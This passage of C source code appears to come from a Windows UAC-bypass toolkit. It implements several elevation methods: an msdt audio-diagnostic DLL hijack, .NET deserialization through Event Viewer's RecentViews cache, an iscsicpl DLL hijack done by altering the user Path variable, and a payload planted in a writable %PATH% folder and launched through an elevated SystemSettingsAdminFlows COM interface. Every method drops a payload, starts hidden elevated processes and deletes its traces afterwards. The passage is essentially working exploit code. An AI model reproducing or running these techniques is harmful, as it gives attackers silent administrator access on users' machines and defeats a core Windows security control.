        if (supRunProcess2(szApp,
            szParams,
            NULL,
            SW_HIDE,
            10000))
        {
            MethodResult = STATUS_SUCCESS;
        }

    } while (FALSE);


    if (bCleanupNeeded) {
        i = 5;
        do {

            if (DeleteFile(szPath))
                break;

            Sleep(1000);
            i--;
        } while (i);

    }

#ifndef _WIN64
    if (g_ctx->IsWow64) {
        supEnableDisableWow64Redirection(FALSE);
    }
#endif

#ifdef _DEBUG
    supSetGlobalCompletionEvent();
#endif

    return MethodResult;
}

#define MSDTAUDIO_RUN_COUNT        1
#define MSDTAUDIO_TIMEOUT          90000
#define MSDTAUDIO_WAIT_COMPLETION  1

/*
* ucmMsdtAudioMethod
*
* Purpose:
*
* Bypass UAC by dll hijack of sdiagnhost, audio diagnostics variant.
* Uses AudioRecordingDiagnostic.xml instead of BluetoothDiagnostic.xml,
* proxy dll AudioDiagnosticUtil.dll.
*
* https://github.com/MemDecompression/msdt-new-uac
*
*/
NTSTATUS ucmMsdtAudioMethod(
    _In_ PVOID ProxyDll,
    _In_ DWORD ProxyDllSize
)
{
    BOOLEAN bCleanupNeeded = FALSE;
    UINT i;
    DWORD dwWait;
    NTSTATUS MethodResult = STATUS_ACCESS_DENIED;
#ifndef _WIN64
    NTSTATUS ntStatus = STATUS_ACCESS_DENIED;
#endif
    HANDLE hWizard = NULL;
    HANDLE hWaitObjects[2];
    WCHAR szPath[MAX_PATH * 2];
    WCHAR szApp[MAX_PATH + 1];
    WCHAR szParams[MAX_PATH * 2];

#ifndef _WIN64
    if (g_ctx->IsWow64) {
        ntStatus = supEnableDisableWow64Redirection(TRUE);
        if (!NT_SUCCESS(ntStatus))
            return ntStatus;

    }
#endif

    do {

        RtlSecureZeroMemory(&szPath, sizeof(szPath));
        if (!SHGetSpecialFolderPath(NULL, (LPWSTR)&szPath, CSIDL_LOCAL_APPDATA, FALSE))
            break;

        supConcatenatePaths(szPath, TEXT("Microsoft\\WindowsApps"), MAX_PATH);
        supConcatenatePaths(szPath, AUDIODEDIAGNOSTICUTIL_DLL, MAX_PATH);

        //
        // Replace default Fubuki dll entry point with new.
        //
        if (!supReplaceDllEntryPoint(ProxyDll,
            ProxyDllSize,
            FUBIKI_ENTRYPOINT_MSDT,
            FALSE))
        {
            break;
        }

        if (!supWriteBufferToFile(szPath, ProxyDll, ProxyDllSize))
            break;

        bCleanupNeeded = TRUE;

        _strcpy(szApp, g_ctx->szSystemRoot);
        supConcatenatePaths(szApp, SYSWOW64_DIR, MAX_PATH);
        supConcatenatePaths(szApp, MSDT_EXE, MAX_PATH);

        _strcpy(szParams, TEXT("-path "));
        _strcat(szParams, g_ctx->szSystemRoot);
        _strcat(szParams, TEXT("diagnostics\\index\\AudioRecordingDiagnostic.xml -skip yes"));

        hWaitObjects[1] = g_ctx->SharedContext.hCompletionEvent;

        i = MSDTAUDIO_RUN_COUNT;

        do {

            if (hWaitObjects[1])
                ResetEvent(hWaitObjects[1]);

            hWizard = supRunProcess3(szApp,
                szParams,
                NULL,
                SW_HIDE);

            if (hWizard == NULL)
                break;

#if (MSDTAUDIO_WAIT_COMPLETION != 0) 
            if (hWaitObjects[1]) {
                hWaitObjects[0] = hWizard;
                dwWait = WaitForMultipleObjects(2, hWaitObjects, FALSE, MSDTAUDIO_TIMEOUT);
            }
            else {
                dwWait = WaitForSingleObject(hWizard, MSDTAUDIO_TIMEOUT);
            }
#else //tests only
            dwWait = WaitForSingleObject(hWizard, MSDTAUDIO_TIMEOUT);
#endif

            //
            // Close the wizard window if it is still running.
            //
            if (dwWait != WAIT_OBJECT_0)
                TerminateProcess(hWizard, WAIT_TIMEOUT);

            CloseHandle(hWizard);
            hWizard = NULL;

            i--;
        } while (i);


    } while (FALSE);


    if (bCleanupNeeded) {

        i = 5;
        do {
            if (DeleteFile(szPath))
                break;

            Sleep(1000);
            i--;
        } while (i);
    }

#ifndef _WIN64
    if (g_ctx->IsWow64) {
        supEnableDisableWow64Redirection(FALSE);
    }
#endif

    supSetGlobalCompletionEvent();
    return MethodResult;
}

/*
* ucmDotNetSerialMethod
*
* Purpose:
*
* Bypass UAC using DotNet Deserialization for eventvwr.
* 
* Fixed in Windows 11.
*
*/
NTSTATUS ucmDotNetSerialMethod(
    _In_ LPWSTR lpszPayload
)
{
    NTSTATUS MethodResult = STATUS_ACCESS_DENIED;
    HANDLE hProcess = NULL;
    PVOID dataBuffer;
    DWORD dataSize;
    LPWSTR lpAppData = NULL, lpTargetPath = NULL;
    SIZE_T memIO;
    WCHAR szTarget[MAX_PATH * 2];

    do {

        //
        // Set payload as environment variable.
        //
        supSetEnvVariable(FALSE, NULL, MYSTERIOUSCUTETHING, lpszPayload);

        //
        // Drop RecentViews cache element to %AppData%.
        //
        if (FAILED(SHGetKnownFolderPath(&FOLDERID_LocalAppData, 0, NULL, &lpAppData)))
            break;

        memIO = (MAX_PATH + _strlen(lpAppData)) * sizeof(WCHAR);
        lpTargetPath = (LPWSTR)supHeapAlloc(memIO);
        if (lpTargetPath == NULL)
            break;

        _strcpy(lpTargetPath, lpAppData);
        _strcat(lpTargetPath, TEXT("\\Microsoft\\Event Viewer\\RecentViews"));

        if (g_ctx->dwBuildNumber < NT_WIN8_RTM) {
            dataBuffer = (PVOID)g_encodedRecentViewsV2;
            dataSize = sizeof(g_encodedRecentViewsV2);
        }
        else {
            dataBuffer = (PVOID)g_encodedRecentViews;
            dataSize = sizeof(g_encodedRecentViews);
        }

        if (!supDecodeAndWriteBufferToFile(lpTargetPath,
            (CONST PVOID)dataBuffer,
            dataSize,
            'zzzz'))
        {
            break;
        }

        //
        // Run eventvwr.exe as final trigger.
        //
        _strcpy(szTarget, g_ctx->szSystemDirectory);
        _strcat(szTarget, MMC_EXE);
        hProcess = supRunProcess3(szTarget, EVENTVWR_MSC, NULL, SW_SHOW);
        if (hProcess) {
            supWaitForChildProcesses(MMC_EXE, 50 * 1000);
            CloseHandle(hProcess);
            MethodResult = STATUS_SUCCESS;
        }

    } while (FALSE);

    CoTaskMemFree(lpAppData);
    if (lpTargetPath) {
        DeleteFile(lpTargetPath);
        supHeapFree(lpTargetPath);
    }

    supSetEnvVariable(TRUE, NULL, MYSTERIOUSCUTETHING, NULL);

    return MethodResult;
}

/*
* ucmIscsiCplMethodCleanup
*
* Purpose:
*
* Post execution cleanup routine.
*
*/
VOID ucmIscsiCplMethodCleanup(
    VOID
)
{
    WCHAR szBuffer[MAX_PATH * 2];

    _strcpy(szBuffer, g_ctx->szTempDirectory);
    _strcat(szBuffer, ISCSIEXE_DLL);
    DeleteFile(szBuffer);
}

/*
* ucmIscsiCplMethod
*
* Purpose:
*
* Bypass UAC by dll hijack of iscsicpl.
* https://github.com/hackerhouse-opensource/iscsicpl_bypassUAC
*
*/
NTSTATUS ucmIscsiCplMethod(
    _In_ PVOID ProxyDll,
    _In_ DWORD ProxyDllSize
)
{
    BOOL bValueSet = FALSE;
    NTSTATUS MethodResult = STATUS_ACCESS_DENIED;
    SIZE_T nLen;
    WCHAR* pszOldEnvValue = NULL;
    WCHAR szBuffer[MAX_PATH * 2];


#ifndef _WIN64
    if (g_ctx->IsWow64) {
        MethodResult = supEnableDisableWow64Redirection(TRUE);
        if (!NT_SUCCESS(MethodResult))
            return MethodResult;
    }
#endif

    do {

        _strcpy(szBuffer, g_ctx->szTempDirectory);
        nLen = _strlen(szBuffer);
        if (szBuffer[nLen - 1] == L'\\') {
            szBuffer[nLen - 1] = 0;
        }

        bValueSet = supReplaceEnvironmentVariableValue(NULL,
            TEXT("Path"),
            REG_EXPAND_SZ,
            szBuffer,
            (PVOID*)&pszOldEnvValue);

        if (!bValueSet)
            break;

        _strcpy(szBuffer, g_ctx->szTempDirectory);
        _strcat(szBuffer, ISCSIEXE_DLL);
        if (!supWriteBufferToFile(szBuffer, ProxyDll, ProxyDllSize))
            break;

        _strcpy(szBuffer, USER_SHARED_DATA->NtSystemRoot);
        _strcat(szBuffer, SYSWOW64_DIR);
        _strcat(szBuffer, ISCSICPL_EXE);
        if (supRunProcess2(szBuffer, NULL, NULL, SW_HIDE, 5000))
            MethodResult = STATUS_SUCCESS;

    } while (FALSE);

    if (pszOldEnvValue) {

        supReplaceEnvironmentVariableValue(NULL,
            TEXT("Path"),
            REG_EXPAND_SZ,
            pszOldEnvValue,
            NULL);

        supHeapFree(pszOldEnvValue);
    }
    else {
        supRegCurrentUserDeleteSubKeyValue(TEXT("Environment"), TEXT("Path"));
    }

#ifndef _WIN64
    if (g_ctx->IsWow64) {
        supEnableDisableWow64Redirection(FALSE);
    }
#endif

#ifdef _DEBUG
    supSetGlobalCompletionEvent();
#endif

    return MethodResult;
}

typedef struct _SUPX_PAYLOAD {
    PVOID ProxyDll;
    DWORD ProxyDllSize;
    NTSTATUS Result;
    LPWSTR TargetFileName;
} SUPX_PAYLOAD, * PSUPX_PAYLOAD;

/*
* ucmxCleanMgrAdminEnumPath
*
* Purpose:
*
* Specific callback used by ucmCleanMgrAdminMethod to store payload
* in a first writable %PATH% location.
*
*/
BOOLEAN CALLBACK ucmxCleanMgrAdminEnumPath(
    _In_ LPCWSTR PathEntry,
    _In_opt_ PVOID Context
)
{
    BOOLEAN bResult = TRUE; //enumerate next
    PSUPX_PAYLOAD pPayload = (PSUPX_PAYLOAD)Context;
    LPWSTR targetFileName;
    SIZE_T cbFileName;

    if (pPayload == NULL)
        return FALSE;

    cbFileName = (MAX_PATH + _strlen(PathEntry)) * sizeof(WCHAR); //give enough space

    targetFileName = (LPWSTR)supHeapAlloc(cbFileName);
    if (targetFileName) {

        _strcpy(targetFileName, PathEntry);
        supConcatenatePaths(targetFileName, ACTIVE_EXE, MAX_PATH);

        if (supWriteBufferToFile(targetFileName, pPayload->ProxyDll, pPayload->ProxyDllSize)) {
            pPayload->Result = STATUS_SUCCESS;
            pPayload->TargetFileName = targetFileName;
            bResult = FALSE; // stop on success
        }

        if (bResult) 
            supHeapFree(targetFileName);
    }

    return bResult;
}

/*
* ucmCleanMgrAdminMethod
*
* Purpose:
*
* Bypass UAC by planting a payload into writetable %PATH% directory and
* calling it through elevated COM server interface of SystemSettingsAdminFlows.exe
* https://mp.weixin.qq.com/s/D_Hchnzlv18naeJrYVJi1A
*
*/
NTSTATUS ucmCleanMgrAdminMethod(
    _In_ PVOID ProxyDll,
    _In_ DWORD ProxyDllSize
)
{
    HRESULT hr_init, hr;
    NTSTATUS MethodResult = STATUS_ACCESS_DENIED;
    ULONGLONG count = 0;
    IUnknown* pUnknown = NULL;
    UICleanmgrAdminHelper* pAdminHelper = NULL;
    UICleanmgrHelper* pHelper = NULL;
    SHELLEXECUTEINFO shinfo;
    SUPX_PAYLOAD payloadData;
    WCHAR szBuffer[MAX_PATH * 2];

    hr_init = CoInitializeEx(NULL, COINIT_MULTITHREADED);

    payloadData.ProxyDll = ProxyDll;
    payloadData.ProxyDllSize = ProxyDllSize;
    payloadData.Result = STATUS_UNSUCCESSFUL;
    payloadData.TargetFileName = NULL;

    do {       
        //
        // Convert Fubuki into payload exe.
        //
        if (!supReplaceDllEntryPoint(
            ProxyDll,
            ProxyDllSize,
            FUBUKI_EXE_ENTRYPOINT,
            TRUE))
        {
            break;
        }

        //
        // Check whenever target is running. If not - start it elevated.
        //
        if (!supIsProcessRunning(SYSTEMADMFLOWS_EXE)) {

            _strcpy(szBuffer, g_ctx->szSystemDirectory);
            _strcat(szBuffer, SYSTEMADMFLOWS_EXE);

            RtlSecureZeroMemory(&shinfo, sizeof(shinfo));
            shinfo.cbSize = sizeof(shinfo);
            shinfo.lpVerb = RUNAS_VERB;
            shinfo.lpFile = szBuffer;
            shinfo.lpParameters = L"CleanmgrAdminHelper";
            shinfo.nShow = SW_HIDE;
            shinfo.fMask = SEE_MASK_NOCLOSEPROCESS;
            if (!ShellExecuteEx(&shinfo)) {
                break;
            }

            //
            // Wait enough time for server to initialize.
            //
            WaitForInputIdle(shinfo.hProcess, 30000);
            Sleep(2000);
            NtClose(shinfo.hProcess);
        }

        //
        // Drop payload as Action.exe into first writable %PATH% directory.
        //
        supEnumPathEnvironmentVariable(ucmxCleanMgrAdminEnumPath, &payloadData);
        if (!NT_SUCCESS(payloadData.Result))
            break;

        //
        // Allocate AdminHelper and CleanmgrHelper interfaces and run payload.
        //
        hr = CoCreateInstance(&CLSID_SystemSettingsAdminFlows, NULL, CLSCTX_LOCAL_SERVER, &IID_IUnknown,
            (LPVOID*)&pUnknown);

        HRESULT_BREAK_ON_FAILED_CHECK_PTR(hr, pUnknown);

        // Target classes are inside SettingsHandlers_StorageSense.dll
        hr = pUnknown->lpVtbl->QueryInterface(pUnknown, &IID_UICleanmgrAdminHelper, (void**)&pAdminHelper);
        pUnknown->lpVtbl->Release(pUnknown);

        HRESULT_BREAK_ON_FAILED_CHECK_PTR(hr, pAdminHelper);

        hr = pAdminHelper->lpVtbl->CreateCleanmgrHelper(pAdminHelper, &pHelper);
        HRESULT_BREAK_ON_FAILED_CHECK_PTR(hr, pHelper);

        // Initialize cleanup sequence.
        hr = pHelper->lpVtbl->Initialize(pHelper, L"C:");
        if (SUCCEEDED(hr)) {
            // Query helper count.
            pHelper->lpVtbl->GetCount(pHelper, &count);
            if (count > 0) {
                // Run payload.
                hr = pHelper->lpVtbl->Purge(pHelper, 0, 0);
            }
        }

        MethodResult = STATUS_SUCCESS;

    } while (FALSE);

    //
    // Cleanup.
    //
    if (pHelper) {
        pHelper->lpVtbl->Release(pHelper);
    }

    if (pAdminHelper) {
        pAdminHelper->lpVtbl->Release(pAdminHelper);
    }

    if (payloadData.TargetFileName) {
        DeleteFile(payloadData.TargetFileName);
        supHeapFree(payloadData.TargetFileName);
    }

    supSetGlobalCompletionEvent();

    if (SUCCEEDED(hr_init))
        CoUninitialize();

    return MethodResult;
}
